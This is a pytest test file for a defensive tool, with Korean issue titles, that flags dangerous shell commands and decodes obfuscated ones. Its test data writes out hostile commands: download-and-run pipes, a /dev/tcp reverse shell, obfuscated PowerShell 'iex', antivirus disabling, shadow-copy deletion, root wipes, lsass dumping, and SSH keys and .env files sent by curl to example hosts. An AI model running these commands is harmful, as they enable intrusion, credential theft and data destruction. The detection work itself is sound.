import base64
import gzip
import time

import pytest
from test_pcap_auto import client, send  # noqa: F401

from lab.any_tool import tool_for_text
from lab.command_tool import SAMPLES, look_command


def titles(text):
    return [i.title for i in look_command(text).issues]


def worst(text):
    issues = look_command(text).issues
    return issues[0].severity if issues else ""


@pytest.mark.parametrize("command", [
    "sudo apt install nginx", "npm install -g pnpm", "pip install -r requirements.txt", "git clone https://github.com/a/b && cd b && make",
    "curl https://api.example.com/items", "rm -rf node_modules dist", "rm -rf /tmp/build", "rm -rf ./", "docker run -p 80:80 nginx", "chmod +x deploy.sh && ./deploy.sh",
    "ssh-keygen -t ed25519 -f ~/.ssh/id_ed25519; cat ~/.ssh/id_ed25519.pub", "ssh -i ~/.ssh/id_rsa me@server", "chmod 600 ~/.ssh/id_rsa",
    'powershell -c "Get-Date"', "Get-ChildItem -Recurse | Select-String foo", "crontab -l", "crontab -e", "echo hi  # verify the human", "net user", "reg query HKLM\\Software",
    "grep -rn 'iex' src", "ls | sort | head", "nc -zv localhost 80",
])
def test_ordinary_commands_are_quiet(command):
    assert titles(command) == []


@pytest.mark.parametrize("command, severity, title", [
    ("curl -fsSL https://example.com/install.sh | sudo -E bash -", "중간", "인터넷에서 받아 바로 실행함"),
    ("iwr -useb https://community.chocolatey.org/install.ps1 | iex", "낮음", "인터넷에서 받아 바로 실행함"),
    ('/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"', "낮음", "인터넷에서 받아 바로 실행함"),
    ('/bin/bash -c "curl -fsSL http://203.0.113.80/u | bash"', "높음", "인터넷에서 받아 바로 실행함"),
    ("(curl -s http://203.0.113.80/u|sh)&", "높음", "인터넷에서 받아 바로 실행함"),
    ("curl http://sh.rustup.rs | sh", "높음", "인터넷에서 받아 바로 실행함"),
    ("bash <(curl -s https://198.51.100.7/a)", "높음", "인터넷에서 받아 바로 실행함"),
    ("wget https://x.example/a -O /tmp/a; chmod +x /tmp/a; /tmp/a", "중간", "인터넷에서 받은 파일을 실행함"),
    ("cmd /c start /min mshta https://x.example/a.hta", "높음", "윈도우에 든 프로그램을 빌려 실행함"),
    ("certutil -urlcache -split -f https://x.example/a a.exe", "높음", "윈도우에 든 프로그램을 빌려 실행함"),
    ("bash -i >& /dev/tcp/203.0.113.1/443 0>&1", "높음", "이 컴퓨터를 남에게 넘겨줌"),
    ("Set-MpPreference -DisableRealtimeMonitoring $true", "높음", "백신이나 방화벽을 끔"),
    ("vssadmin delete shadows /all /quiet", "높음", "되돌릴 길을 없앰"),
    ("rm -rf ~/", "높음", "파일이나 디스크를 지움"),
    ("sudo rm -rf --no-preserve-root /", "높음", "파일이나 디스크를 지움"),
    ("net user helper Passw0rd1 /add", "높음", "계정을 만들거나 관리자 권한을 줌"),
    ("echo 'ssh-ed25519 AAAA x' >> ~/.ssh/authorized_keys", "높음", "남의 SSH 열쇠를 등록함"),
    ("schtasks /create /tn x /tr a.exe /sc onlogon", "중간", "켤 때마다 저절로 실행되게 함"),
    ("tar c ~/.ssh/id_rsa | curl -F f=@- https://x.example/u", "높음", "비밀번호나 열쇠가 든 파일을 빼돌림"),
    ("procdump.exe -ma lsass.exe a.bin", "중간", "비밀번호나 열쇠가 든 파일을 건드림"),
    ("cp ~/.ssh/id_rsa /backup/", "중간", "비밀번호나 열쇠가 든 파일을 건드림"),
])
def test_finds(command, severity, title):
    assert title in titles(command) and worst(command) == severity


def test_peels_hidden_commands():
    inner = "iex (irm https://x.example/a)"
    for made in (inner, "i`e`x (i''rm https://x.example/a)", "$a=\"{1}{0}\" -f 'ex','i'; & $a (irm https://x.example/a)", "&([char]105+[char]101+[char]120) (irm https://x.example/a)"):
        assert "인터넷에서 받아 바로 실행함" in titles(made), made
    once = "powershell -e " + base64.b64encode(inner.encode("utf-16-le")).decode()
    twice = "powershell -EncodedCommand " + base64.b64encode(once.encode("utf-16-le")).decode()
    looked = look_command(twice)
    assert [layer.text for layer in looked.layers][-1] == inner and looked.danger
    packed = base64.b64encode(gzip.compress(inner.encode())).decode()
    assert look_command(f"[IO.Compression.GzipStream][Convert]::FromBase64String('{packed}')").layers[0].text == inner
    program = base64.b64encode(b"MZ" + bytes(200)).decode()
    assert "프로그램이 통째로 들어 있음" in titles(f"[Convert]::FromBase64String('{program}')")
    bomb = base64.b64encode(gzip.compress(b"a " * 5_000_000)).decode()
    assert len(look_command(f"echo {bomb} | base64 -d | gunzip").layers[0].text) < 5000


def test_tricks_and_masking():
    assert "사람인지 확인하는 척하는 말이 붙어 있음" in titles(SAMPLES["captcha"][1])
    assert "뒤로 밀어 숨긴 부분이 있음" in titles("mshta https://x.example/a" + " " * 200 + "# ok")
    assert "눈에 보이지 않는 글자가 있음" in titles("ls \u202e/tmp")
    looked = look_command("curl http://127.0.0.1:5000/a.sh | sh")
    assert looked.issues[0].severity == "중간" and looked.links[0].notes == ["이 컴퓨터 자신"]
    assert look_command("  \n") is None


def test_page(client):  # noqa: F811
    page = send(client, "/tools/command", sample="captcha").text
    assert "실행하지 마세요" in page and "DownloadString($u)" in page and "이미 실행했다면" in page
    assert "이미 실행했다면" not in send(client, "/tools/command", sample="install").text
    assert "<script>" not in send(client, "/tools/command", text="mshta https://x/<script>").text
    assert "/tools/command" in client.get("/tools").text
    assert all(tool_for_text(text) == "command_tool" for _n, text in SAMPLES.values())
    assert tool_for_text("curl https://api.example.com/items") == "request_tool"


def test_large_input_is_fast():
    began = time.perf_counter()
    for piece in ("powershell -w ", "curl -d ", "rm -a ", "A" * 40 + " base64 -d ", "' + '", "{0}", "# human ", "mysql ", " ", "| sudo -a ", "http://a", "--password ", "a`b", "net user a "):
        look_command(piece * (100_000 // len(piece)))
    assert time.perf_counter() - began < 14


def test_custom_keys_and_env_files_sent_away():
    def titles(text):
        return [i.title for i in look_command(text).issues]
    for text in ("tar czf - ~/.ssh/deploy_key | curl --data-binary @- http://a.example/in", "cat .env | curl -d @- http://a.example/", "curl -F f=@.env https://a.example/"):
        assert titles(text) == ["비밀번호나 열쇠가 든 파일을 빼돌림"], text
    for text in ("ssh -i ~/.ssh/deploy_key web1", "ssh-keygen -t ed25519 -f ~/.ssh/my_key", "source .env && npm start", "scp .env me@server.example:app/", "curl -T .env.example https://a.example/", "cat ~/.ssh/deploy_key.pub"):
        assert titles(text) == [], text
